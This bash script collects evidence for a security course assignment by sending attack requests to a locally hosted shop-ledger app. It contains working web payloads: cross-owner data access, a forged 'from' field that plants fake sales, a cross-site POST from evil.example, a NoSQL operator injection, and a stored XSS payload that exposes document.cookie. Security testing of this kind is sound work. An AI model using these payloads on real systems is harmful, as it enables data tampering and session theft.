#!/usr/bin/env bash
# Collects the Part B evidence for Assignment 4 against a running server.
#   bash scripts/evidence.sh http://localhost:3100 docs/evidence/before
# If OWNER_PIN is set, the script first logs in and uses the session cookie
# for the "legitimate" requests (the after state needs it).
B=${1:-http://localhost:3100}
OUT=${2:-docs/evidence/out}
mkdir -p "$OUT"
JAR=$(mktemp)
VICTIM=923001234567
ATTACKER_PHONE=923339876543
run() { echo "\$ $*" | sed -E "s# -b /tmp/tmp\.[A-Za-z0-9]+##"; "$@"; echo; echo; }
FROMFIELD="\"from\":\"$VICTIM\","; [ -n "$OWNER_PIN" ] && FROMFIELD=""

if [ -n "$OWNER_PIN" ]; then
  curl -s -c "$JAR" -X POST "$B/api/auth/login" -H "Content-Type: application/json" -H "Origin: $B" \
    -d "{\"phone\":\"$VICTIM\",\"pin\":\"$OWNER_PIN\"}" > /dev/null
fi

{
  echo "# 1. Response headers of the page"
  run curl -sS -o /dev/null -D - -b "$JAR" "$B/"
} > "$OUT/1-headers.txt" 2>&1

{
  echo "# 4a. Shop data of owner $VICTIM requested WITHOUT any credentials"
  run curl -sS -i "$B/api/debug/$VICTIM"
  echo "# 4b. Attacker writes a fake sale into owner $VICTIM's books by choosing 'from'"
  run curl -sS -i -X POST "$B/api/simulate/text" -H "Content-Type: application/json" \
      -d "{\"from\":\"$VICTIM\",\"text\":\"Ali ne 500 rupay wapas diye\"}"
  if [ -n "$ATTACKER_PIN" ]; then
    AJAR=$(mktemp)
    curl -s -c "$AJAR" -X POST "$B/api/auth/login" -H "Content-Type: application/json" -H "Origin: $B" -d "{\"phone\":\"$ATTACKER_PHONE\",\"pin\":\"$ATTACKER_PIN\"}" > /dev/null
    echo "# 4c. Owner $ATTACKER_PHONE is logged in (valid session cookie) and asks for owner $VICTIM's shop"
    echo "\$ curl -sS -i --cookie 'dukaan_session=<session of $ATTACKER_PHONE>' $B/api/debug/$VICTIM"
    curl -sS -i -b "$AJAR" "$B/api/debug/$VICTIM"; echo; echo
    echo "# 4d. Cross-site POST (Origin: https://evil.example) with a valid session cookie"
    echo "\$ curl -sS -i --cookie 'dukaan_session=<valid>' -H 'Origin: https://evil.example' -X POST $B/api/simulate/text -d '{\"text\":\"Bilal ko 2000 de diye\"}'"
    curl -sS -i -b "$AJAR" -H "Origin: https://evil.example" -H "Content-Type: application/json" -X POST "$B/api/simulate/text" -d '{"text":"Bilal ko 2000 de diye"}'; echo; echo
    rm -f "$AJAR"
  fi
} > "$OUT/4-authorization.txt" 2>&1

LONG=$(printf 'cheeni %.0s' $(seq 1 3000))
{
  echo "# 3a. 'from' is an object instead of a phone number, text is 21,000 characters"
  echo "\$ curl -sS -i -X POST $B/api/simulate/text -H 'Content-Type: application/json' -d '{\"from\":{\"\$ne\":null},\"text\":\"cheeni cheeni ... (3000 times)\"}' | head -c 1000"
  curl -sS -i -b "$JAR" -X POST "$B/api/simulate/text" -H "Content-Type: application/json" -H "Origin: $B" -d "{\"from\":{\"\$ne\":null},\"text\":\"$LONG\"}" | head -c 1000
  echo; echo
  echo "# 3b. Malformed JSON body"
  run curl -sS -i -b "$JAR" -X POST "$B/api/simulate/text" -H "Content-Type: application/json" -H "Origin: $B" -d '{"text": "aaj ka hisaab'
} > "$OUT/3-validation.txt" 2>&1

{
  echo "# 5. Stored XSS payload sent as a normal sale message"
  PAYLOAD='Ali ko 5 kilo aata 120 rupay kilo udhaar diya <img src=x onerror=\"document.body.insertAdjacentHTML(`afterbegin`,`<h1 id=xss style=background:red;color:white;padding:8px;margin:0>XSS executed. document.cookie = [${document.cookie}]</h1>`)\">'
  run curl -sS -b "$JAR" -X POST "$B/api/simulate/text" -H "Content-Type: application/json" -H "Origin: $B" -d "{$FROMFIELD\"text\":\"$PAYLOAD\"}"
} > "$OUT/5-xss.txt" 2>&1

{
  echo "# 6. 15 requests in a row to /api/simulate/text (each one can call the paid Claude API)"
  echo "\$ for i in \$(seq 1 15); do curl -s -o /dev/null -w '%{http_code} ' -X POST $B/api/simulate/text -d '{\"text\":\"Aaj ka hisaab batao\"}'; done"
  for i in $(seq 1 15); do
    curl -s -o /dev/null -b "$JAR" -w '%{http_code} ' -X POST "$B/api/simulate/text" -H "Content-Type: application/json" -H "Origin: $B" -d '{"text":"Aaj ka hisaab batao"}'
  done
  echo; echo
  echo "# Last response in full"
  run curl -sS -i -b "$JAR" -X POST "$B/api/simulate/text" -H "Content-Type: application/json" -H "Origin: $B" -d '{"text":"Aaj ka hisaab batao"}'
} > "$OUT/6-rate-limit.txt" 2>&1


rm -f "$JAR"
echo "Evidence written to $OUT"
